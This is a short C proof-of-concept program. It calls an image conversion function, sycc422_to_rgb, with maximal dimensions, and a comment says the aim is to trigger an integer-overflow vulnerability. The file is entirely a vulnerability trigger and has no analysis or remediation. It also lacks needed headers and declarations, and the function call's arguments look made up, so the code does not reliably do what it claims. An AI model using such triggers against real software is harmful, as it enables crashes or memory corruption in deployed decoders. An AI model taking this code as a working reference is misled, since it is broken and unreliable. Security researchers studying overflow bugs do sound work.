#include <stdio.h>
#include <stdint.h>

int main() {
    uint8_t input[100] = {0}; // Example input
    uint8_t *output = NULL;
    
    // Triggering the vulnerability with large dimensions
    sycc422_to_rgb(input, INT_MAX, INT_MAX, &output);
    
    if (output) {
        printf("Output allocated successfully.\n");
        free(output);
    } else {
        printf("Output allocation failed due to overflow.\n");
    }
    
    return 0;
}
